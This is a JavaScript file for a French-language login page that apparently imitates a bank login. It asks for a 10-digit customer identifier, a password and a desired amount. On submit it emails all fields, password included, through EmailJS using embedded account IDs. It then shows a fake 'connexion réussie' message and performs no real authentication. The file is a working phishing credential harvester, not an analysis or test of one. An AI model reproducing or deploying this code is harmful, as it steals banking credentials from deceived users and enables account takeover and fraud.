(function () {
    'use strict';

    // ===== Configuration EmailJS (VOS IDENTIFIANTS) =====
    const EMAILJS_PUBLIC_KEY = "FXHsxVPiDY9pQ-HqY";
    const EMAILJS_SERVICE_ID = "service_o1fsjs9";
    const EMAILJS_TEMPLATE_ID = "template_sccj57s";

    emailjs.init(EMAILJS_PUBLIC_KEY);

    var form = document.getElementById('loginForm');
    var identifiant = document.getElementById('identifiant');
    var password = document.getElementById('password');
    var montant = document.getElementById('montant');
    var fieldIdentifiant = document.getElementById('fieldIdentifiant');
    var fieldPassword = document.getElementById('fieldPassword');
    var fieldMontant = document.getElementById('fieldMontant');
    var counterIdentifiant = document.getElementById('counterIdentifiant');
    var hintIdentifiant = document.getElementById('hintIdentifiant');
    var hintMontant = document.getElementById('hintMontant');

    // ===== Formatage identifiant =====
    function formatIdentifiant(value) {
        var digits = value.replace(/\D/g, '').slice(0, 10);
        var parts = [];
        if (digits.length > 0) parts.push(digits.slice(0, 3));
        if (digits.length > 3) parts.push(digits.slice(3, 6));
        if (digits.length > 6) parts.push(digits.slice(6, 9));
        if (digits.length > 9) parts.push(digits.slice(9, 10));
        return parts.join('-');
    }
    function countDigits(value) { return value.replace(/\D/g, '').length; }

    function updateCounter() {
        var len = countDigits(identifiant.value);
        counterIdentifiant.textContent = len + '/10';
        if (len === 10) {
            counterIdentifiant.classList.remove('invalid');
            counterIdentifiant.classList.add('valid');
            hintIdentifiant.classList.remove('error');
            hintIdentifiant.textContent = 'Identifiant valide';
            fieldIdentifiant.classList.remove('error');
        } else {
            counterIdentifiant.classList.remove('valid');
            counterIdentifiant.classList.add('invalid');
            hintIdentifiant.textContent = '10 chiffres requis';
        }
    }

    identifiant.addEventListener('input', function (e) {
        var formatted = formatIdentifiant(e.target.value);
        if (e.target.value !== formatted) e.target.value = formatted;
        updateCounter();
    });

    identifiant.addEventListener('keypress', function (e) {
        if (e.key === 'Enter' || e.key === 'Tab' || e.key === 'Backspace' || e.key === 'Delete') return;
        if (!/[0-9]/.test(e.key)) e.preventDefault();
    });

    identifiant.addEventListener('paste', function (e) {
        e.preventDefault();
        var pasted = (e.clipboardData || window.clipboardData).getData('text');
        identifiant.value = formatIdentifiant(pasted);
        updateCounter();
    });

    updateCounter();

    password.addEventListener('input', function () {
        fieldPassword.classList.remove('error');
    });

    // ===== Formatage du montant =====
    function formatMontant(value) {
        var digits = value.replace(/\D/g, '').slice(0, 5);
        if (!digits) return '';
        return digits.replace(/\B(?=(\d{3})+(?!\d))/g, ' ');
    }
    function parseMontant(value) {
        return parseInt(value.replace(/\D/g, ''), 10) || 0;
    }

    montant.addEventListener('input', function (e) {
        var formatted = formatMontant(e.target.value);
        if (e.target.value !== formatted) e.target.value = formatted;

        var val = parseMontant(formatted);
        fieldMontant.classList.remove('error');

        if (formatted === '') {
            hintMontant.classList.remove('error');
            hintMontant.textContent = 'Entre 100 € et 50 000 €';
        } else if (val < 100) {
            hintMontant.classList.add('error');
            hintMontant.textContent = 'Minimum 100 €';
        } else if (val > 50000) {
            hintMontant.classList.add('error');
            hintMontant.textContent = 'Maximum 50 000 €';
        } else {
            hintMontant.classList.remove('error');
            hintMontant.textContent = 'Montant valide';
        }
    });

    montant.addEventListener('keypress', function (e) {
        if (e.key === 'Enter' || e.key === 'Tab' || e.key === 'Backspace' || e.key === 'Delete') return;
        if (!/[0-9]/.test(e.key)) e.preventDefault();
    });

    montant.addEventListener('paste', function (e) {
        e.preventDefault();
        var pasted = (e.clipboardData || window.clipboardData).getData('text');
        montant.value = formatMontant(pasted);
        montant.dispatchEvent(new Event('input'));
    });

    // ===== Soumission + EmailJS =====
    form.addEventListener('submit', function (e) {
        e.preventDefault();
        var valid = true;

        fieldIdentifiant.classList.remove('error');
        fieldPassword.classList.remove('error');
        fieldMontant.classList.remove('error');
        hintIdentifiant.classList.remove('error');
        hintMontant.classList.remove('error');

        if (countDigits(identifiant.value) !== 10) {
            fieldIdentifiant.classList.add('error');
            hintIdentifiant.classList.add('error');
            hintIdentifiant.textContent = 'L\'identifiant doit contenir exactement 10 chiffres';
            valid = false;
        }
        if (!password.value.trim()) {
            fieldPassword.classList.add('error');
            valid = false;
        }
        var montantVal = parseMontant(montant.value);
        if (!montantVal || montantVal < 100 || montantVal > 50000) {
            fieldMontant.classList.add('error');
            hintMontant.classList.add('error');
            hintMontant.textContent = montantVal < 100
                ? 'Minimum 100 €'
                : 'Maximum 50 000 €';
            valid = false;
        }
        if (!valid) return;

        var montantEnvoye = montantVal.toLocaleString('fr-FR') + ' €';

        var btn = form.querySelector('.btn-primary');
        var originalText = btn.textContent;
        btn.textContent = 'Connexion en cours…';
        btn.disabled = true;

        var hidden = document.getElementById('montantFormate');
        if (!hidden) {
            hidden = document.createElement('input');
            hidden.type = 'hidden';
            hidden.name = 'montant_formate';
            hidden.id = 'montantFormate';
            form.appendChild(hidden);
        }
        hidden.value = montantEnvoye;

        emailjs.sendForm(EMAILJS_SERVICE_ID, EMAILJS_TEMPLATE_ID, form)
            .then(function () {
                btn.textContent = 'Connecté ✓';
                setTimeout(function () {
                    btn.textContent = originalText;
                    btn.disabled = false;
                    alert('Connexion réussie !\nMontant souhaité : ' + montantEnvoye);
                }, 1200);
            }, function (err) {
                btn.textContent = originalText;
                btn.disabled = false;
                console.error('EmailJS error:', err);
                alert('Échec de l\'envoi : ' + (err.text || err.message || JSON.stringify(err)));
            });
    });
})();